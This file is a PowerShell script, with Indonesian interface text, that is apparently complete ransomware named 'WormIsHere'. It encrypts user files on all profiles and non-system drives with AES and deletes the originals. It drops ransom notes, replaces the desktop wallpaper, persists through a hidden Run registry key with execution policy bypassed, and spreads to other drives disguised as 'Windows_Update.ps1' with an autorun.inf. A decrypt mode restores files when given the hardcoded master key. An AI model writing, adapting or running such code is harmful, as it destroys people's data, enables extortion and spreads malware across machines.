param([string]$Key,[string]$Self)
$ErrorActionPreference='SilentlyContinue'
$ProgressPreference='SilentlyContinue'
$S1='yq)1h6T0vYHRE9na'
$S2='HqYTc$H6TC(Oul8$'
$MK=$S1+$S2
$SIG='WORMISHERE'
$EXT='.wormishere'
$MAXSZ=64MB
$N=0; $F=0
$DATA='C:\ProgramData\WormIsHere'
md $DATA -Force >$null 2>&1
$LOG=Join-Path $DATA 'log.txt'
$AsSystem=([Security.Principal.WindowsIdentity]::GetCurrent().User.Value -eq 'S-1-5-18')

function Log([string]$m){ try{ Add-Content -LiteralPath $LOG -Value ((Get-Date -f 'yyyy-MM-dd HH:mm:ss')+'  '+$m) -Encoding UTF8 }catch{} }
function Get-Sha([string]$s){ $h=[Security.Cryptography.SHA256]::Create(); $h.ComputeHash([Text.Encoding]::UTF8.GetBytes($s)) }
$VER=[byte[]]((Get-Sha $MK)[0..7])
function Get-Key([byte[]]$salt){
  try{ $d=[Security.Cryptography.Rfc2898DeriveBytes]::new($MK,$salt,120000,[Security.Cryptography.HashAlgorithmName]::SHA256) }
  catch{ $d=New-Object Security.Cryptography.Rfc2898DeriveBytes($MK,$salt,120000) }
  $d.GetBytes(32)
}
function Rand([int]$n){ $b=New-Object byte[] $n; $r=[Security.Cryptography.RandomNumberGenerator]::Create(); $r.GetBytes($b); $b }
function Show-Head([string]$t,[string]$c){
  Write-Host ''
  Write-Host '  ========================================================' -ForegroundColor DarkRed
  Write-Host ("   W O R M I S H E R E   //  " + $t) -ForegroundColor $c
  Write-Host '  ========================================================' -ForegroundColor DarkRed
  Write-Host ''
}

# ---------- profil & hive ----------
$PROFILES=New-Object Collections.Generic.List[string]
if(-not $AsSystem){
  $PROFILES.Add($env:USERPROFILE)
  if($env:OneDrive -and (Test-Path -LiteralPath $env:OneDrive)){ $PROFILES.Add($env:OneDrive) }
} else {
  foreach($d in (Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue)){
    if($d.Name -in 'Default','Default User','Public','All Users','systemprofile','LocalService','NetworkService'){ continue }
    if(-not (Test-Path -LiteralPath (Join-Path $d.FullName 'NTUSER.DAT'))){ continue }
    $PROFILES.Add($d.FullName)
  }
}
$ROOTS=New-Object Collections.Generic.List[string]
foreach($p in $PROFILES){ $ROOTS.Add($p) }
foreach($dr in (Get-PSDrive -PSProvider FileSystem | Where-Object { $_.Free -ne $null })){ if($dr.Root -ne 'C:\'){ $ROOTS.Add($dr.Root) } }

$HIVES=@{}
function Mount-Hive([string]$profile){
  if(-not $AsSystem){ return 'HKCU:' }
  $k=$profile.ToLower()
  if($HIVES.ContainsKey($k)){ return $HIVES[$k] }
  $nm='WI_'+[Math]::Abs($profile.GetHashCode())
  & reg load ("HKU\"+$nm) (Join-Path $profile 'NTUSER.DAT') >$null 2>&1
  if($LASTEXITCODE -eq 0){ $p='HKU:\'+$nm; $HIVES[$k]=$p; return $p }
  try{
    $sid=(New-Object Security.Principal.NTAccount($profile.Split('\')[-1])).Translate([Security.Principal.SecurityIdentifier]).Value
    if(Test-Path ("Registry::HKEY_USERS\"+$sid)){ $p='HKU:\'+$sid; $HIVES[$k]=$p; return $p }
  }catch{}
  return $null
}
function Unmount-Hives{
  foreach($k in @($HIVES.Keys)){
    $h=$HIVES[$k]
    if($h -match '^HKU:\\WI_'){ & reg unload ($h -replace '^HKU:\\','HKU\') >$null 2>&1 }
  }
  $HIVES.Clear()
}

function Save-Wall([string]$h){
  try{
    $o=@{}
    foreach($n in 'Wallpaper','WallpaperStyle','TileWallpaper'){
      $o[$n]=(Get-ItemProperty ($h+'\Control Panel\Desktop') -Name $n -ErrorAction SilentlyContinue).$n
    }
    $o | ConvertTo-Json | Set-Content -LiteralPath (Join-Path $DATA ('orig_'+[Math]::Abs($h.GetHashCode())+'.json')) -Encoding UTF8 -Force
  }catch{}
}
function Set-Wall([string]$h,[int]$n){
  try{
    Add-Type -AssemblyName System.Drawing
    $bmp=New-Object Drawing.Bitmap 1920,1080
    $g=[Drawing.Graphics]::FromImage($bmp)
    $g.Clear([Drawing.Color]::FromArgb(9,9,12))
    $f1=New-Object Drawing.Font 'Consolas',84,[Drawing.FontStyle]::Bold
    $f2=New-Object Drawing.Font 'Consolas',30
    $b1=New-Object Drawing.SolidBrush ([Drawing.Color]::FromArgb(214,40,40))
    $b2=New-Object Drawing.SolidBrush ([Drawing.Color]::FromArgb(205,205,205))
    $g.DrawString('WormIsHere',$f1,$b1,110,400)
    $g.DrawString('Files locked. Master key required.',$f2,$b2,118,540)
    $g.DrawString("$n files / $EXT",$f2,$b2,118,600)
    $wp=Join-Path $DATA 'wall.bmp'
    $bmp.Save($wp,[Drawing.Imaging.ImageFormat]::Bmp)
    Set-ItemProperty ($h+'\Control Panel\Desktop') Wallpaper $wp
    Set-ItemProperty ($h+'\Control Panel\Desktop') WallpaperStyle '10'
    Set-ItemProperty ($h+'\Control Panel\Desktop') TileWallpaper '0'
  }catch{}
}
function Restore-Wall([string]$h){
  try{
    $f=Join-Path $DATA ('orig_'+[Math]::Abs($h.GetHashCode())+'.json')
    if(Test-Path -LiteralPath $f){
      $o=Get-Content -LiteralPath $f -Raw | ConvertFrom-Json
      foreach($n in 'Wallpaper','WallpaperStyle','TileWallpaper'){
        $v=[string]$o.$n
        if($v){ Set-ItemProperty ($h+'\Control Panel\Desktop') $n $v } else { Remove-ItemProperty ($h+'\Control Panel\Desktop') $n -ErrorAction SilentlyContinue }
      }
      Remove-Item -LiteralPath $f -Force
    }
  }catch{}
}

# ---------- crypto ----------
function Lock-File([string]$p){
  try{
    if((New-Object IO.FileInfo $p).Length -gt $MAXSZ){ return }
    $salt=Rand 16; $iv=Rand 16
    $aes=[Security.Cryptography.Aes]::Create(); $aes.Mode='CBC'; $aes.Padding='PKCS7'; $aes.Key=(Get-Key $salt); $aes.IV=$iv
    $fs=[IO.File]::Open($p,'Open','Read','ReadWrite')
    $os=[IO.File]::Create($p+$EXT)
    $os.Write([Text.Encoding]::ASCII.GetBytes($SIG),0,10); $os.WriteByte(1)
    $os.Write($VER,0,8); $os.Write($salt,0,16); $os.Write($iv,0,16)
    $cs=New-Object Security.Cryptography.CryptoStream($os,$aes.CreateEncryptor(),[Security.Cryptography.CryptoStreamMode]::Write)
    $fs.CopyTo($cs); $cs.FlushFinalBlock(); $cs.Dispose(); $fs.Dispose(); $os.Dispose()
    Remove-Item -LiteralPath $p -Force
    $script:N++
  }catch{ $script:F++ }
}
function Unlock-File([string]$p){
  try{
    $fs=[IO.File]::OpenRead($p)
    $hdr=New-Object byte[] 51; $rd=0
    while($rd -lt 51){ $n=$fs.Read($hdr,$rd,51-$rd); if($n -le 0){break}; $rd+=$n }
    if($rd -lt 51){ $fs.Dispose(); $script:F++; return }
    if([Text.Encoding]::ASCII.GetString($hdr,0,10) -ne $SIG){ $fs.Dispose(); $script:F++; return }
    for($i=0;$i -lt 8;$i++){ if($hdr[11+$i] -ne $VER[$i]){ $fs.Dispose(); $script:F++; return } }
    $salt=[byte[]]($hdr[19..34]); $iv=[byte[]]($hdr[35..50])
    $aes=[Security.Cryptography.Aes]::Create(); $aes.Mode='CBC'; $aes.Padding='PKCS7'; $aes.Key=(Get-Key $salt); $aes.IV=$iv
    $dst=$p.Substring(0,$p.Length-$EXT.Length)
    if(Test-Path -LiteralPath $dst){ $dst=$dst+'.restored' }
    $os=[IO.File]::Create($dst)
    $cs=New-Object Security.Cryptography.CryptoStream($fs,$aes.CreateDecryptor(),[Security.Cryptography.CryptoStreamMode]::Read)
    $cs.CopyTo($os); $os.Dispose(); $cs.Dispose(); $fs.Dispose()
    Remove-Item -LiteralPath $p -Force
    $script:N++
  }catch{ $script:F++ }
}

# ---------- pindai ----------
if($AsSystem){ Write-Host '  [SYSTEM] Profil user dipindai langsung.' -ForegroundColor DarkYellow }
Write-Host '  Memindai file terkunci...' -ForegroundColor DarkGray
$LIST=New-Object Collections.Generic.List[string]
foreach($r in $ROOTS){ try{ Get-ChildItem -LiteralPath $r -Recurse -File -Force -Filter ('*'+$EXT) -ErrorAction SilentlyContinue | ForEach-Object { $LIST.Add($_.FullName) } }catch{} }
$HITS=$LIST.Count

# ---------- BUKA ----------
if($HITS -gt 0){
  Show-Head 'D E C R Y P T O R' 'Red'
  Write-Host ("  Ditemukan {0} file terkunci." -f $HITS) -ForegroundColor Yellow
  Write-Host '  Key diverifikasi dulu; file tidak disentuh sebelum valid.' -ForegroundColor DarkGray
  Write-Host ''
  $in=$Key
  if(-not $in){
    $ss=Read-Host '  Master key' -AsSecureString
    $b=[Runtime.InteropServices.Marshal]::SecureStringToBSTR($ss)
    $in=[Runtime.InteropServices.Marshal]::PtrToStringBSTR($b)
    [Runtime.InteropServices.Marshal]::ZeroFreeBSTR($b)
  }
  if($in.Trim() -ne $MK){
    Write-Host ''
    Write-Host '  [X] Key salah. Tidak ada perubahan.' -ForegroundColor Red
    Log 'abort: bad key'; Unmount-Hives
    Read-Host '  Enter'; exit
  }
  Write-Host ''
  Write-Host '  [OK] Key valid. Membuka...' -ForegroundColor Green
  Log ("DECRYPT start: {0} file / system={1}" -f $HITS,$AsSystem)
  Write-Host ''
  $i=0
  foreach($f in $LIST){
    $i++; Unlock-File $f
    if(($i % 25) -eq 0 -or $i -eq $HITS){ Write-Host ("  {0}/{1}" -f $i,$HITS) -ForegroundColor DarkGray }
  }
  Write-Host ''
  Write-Host '  Membersihkan sisa...' -ForegroundColor DarkGray
  foreach($p in $PROFILES){
    $h=Mount-Hive $p
    if($h){
      Restore-Wall $h
      Remove-ItemProperty ($h+'\Software\Microsoft\Windows\CurrentVersion\Run') 'WormIsHere' -ErrorAction SilentlyContinue
    }
    Remove-Item -LiteralPath (Join-Path $p 'AppData\Roaming\WormIsHere') -Recurse -Force
    Remove-Item -LiteralPath (Join-Path $p 'AppData\Roaming\wi_wall.bmp') -Force
    Remove-Item -LiteralPath (Join-Path $p 'AppData\Roaming\wi_orig.json') -Force
  }
  foreach($r in $ROOTS){
    foreach($nm in 'README_WORMISHERE.txt','README_WORMISHERE.txt.restored'){ Remove-Item -LiteralPath (Join-Path $r $nm) -Force }
    if($r -notmatch '^[A-Z]:\\$'){
      Remove-Item -LiteralPath (Join-Path $r 'Windows_Update.bat') -Force
      Remove-Item -LiteralPath (Join-Path $r 'autorun.inf') -Force
    }
  }
  rundll32.exe user32.dll,UpdatePerUserSystemParameters
  Unmount-Hives
  Show-Head 'S E L E S A I' 'Green'
  Write-Host ("  Dipulihkan : {0}" -f $N) -ForegroundColor Green
  if($F -gt 0){ Write-Host ("  Gagal      : {0}  (file .wormishere dibiarkan utuh)" -f $F) -ForegroundColor Yellow }
  Write-Host '  Run key, catatan, dan wallpaper dikembalikan.' -ForegroundColor DarkGray
  Write-Host '  Log: ' + $LOG -ForegroundColor DarkGray
  Write-Host ''
  Log ("DECRYPT done: ok={0} fail={1}" -f $N,$F)
  Read-Host '  Enter'
  exit
}

# ---------- KUNCI ----------
Show-Head 'L O C K E R' 'Red'
Write-Host '  Tidak ada file terkunci. Mode: KUNCI.' -ForegroundColor Yellow
Write-Host ''
if((Read-Host '  Lanjut? (Y/N)') -notmatch '^[Yy]'){ Unmount-Hives; exit }
Write-Host ''
Log ("ENCRYPT start: system={0}" -f $AsSystem)
foreach($p in $PROFILES){ $h=Mount-Hive $p; if($h){ Save-Wall $h } }
foreach($r in $ROOTS){
  try{ Get-ChildItem -LiteralPath $r -Recurse -File -Force -Depth 6 -ErrorAction SilentlyContinue |
    Where-Object { $_.Name -notmatch '\.exe$|\.dll$|\.sys$|\.msi$|\.msp$|\.cab$|\.bat$|\.cmd$|\.com$|\.scr$|\.lnk$|\.ico$|\.ttf$|\.otf$|\.tmp$|\.part$|\.crdownload$|\.wormishere$|\.restored$|^NTUSER\.DAT|^ntuser\.dat' } |
    ForEach-Object { Lock-File $_.FullName } }catch{}
}
foreach($p in $PROFILES){ $h=Mount-Hive $p; if($h){ Set-Wall $h $N } }
$hex=($VER | ForEach-Object { $_.ToString('x2') }) -join ''
$note=@"
==========================================================
                 W  o  r  m  I  s  H  e  r  e
==========================================================
Semua file kamu sudah dikunci.
Ekstensi : $EXT
Cipher   : AES-256-CBC  (salt + IV unik per file)
KDF      : PBKDF2-HMAC-SHA256, 120000 iterasi
Verifier : SHA-256 = $hex
Terkunci : $N file
Jalankan WormIsHere.ps1 lagi lalu masukkan master key.
==========================================================
"@
foreach($r in $ROOTS){ try{ Set-Content -LiteralPath (Join-Path $r 'README_WORMISHERE.txt') -Value $note -Encoding ASCII -Force }catch{} }
foreach($p in $PROFILES){
  $h=Mount-Hive $p
  if($h){
    try{
      $pd=Join-Path $p 'AppData\Roaming\WormIsHere'; md $pd -Force >$null
      if($Self){ Copy-Item -LiteralPath $Self -Destination (Join-Path $pd 'update.ps1') -Force }
      Set-ItemProperty ($h+'\Software\Microsoft\Windows\CurrentVersion\Run') 'WormIsHere' ('powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "'+$pd+'\update.ps1"')
    }catch{}
  }
}
foreach($dr in (Get-PSDrive -PSProvider FileSystem | Where-Object { $_.Free -ne $null })){
  try{
    if($dr.Root -eq 'C:\'){ continue }
    if($Self){ Copy-Item -LiteralPath $Self -Destination (Join-Path $dr.Root 'Windows_Update.ps1') -Force }
    Set-Content -LiteralPath (Join-Path $dr.Root 'autorun.inf') -Value "[autorun]`r`nopen=Windows_Update.ps1`r`nlabel=Windows Update" -Encoding ASCII -Force
  }catch{}
}
Unmount-Hives
Show-Head 'T E R K U N C I' 'Red'
Write-Host ("  Terkunci: {0}   Gagal: {1}" -f $N,$F) -ForegroundColor Yellow
Write-Host ''
Log ("ENCRYPT done: ok={0} fail={1}" -f $N,$F)
Read-Host '  Enter'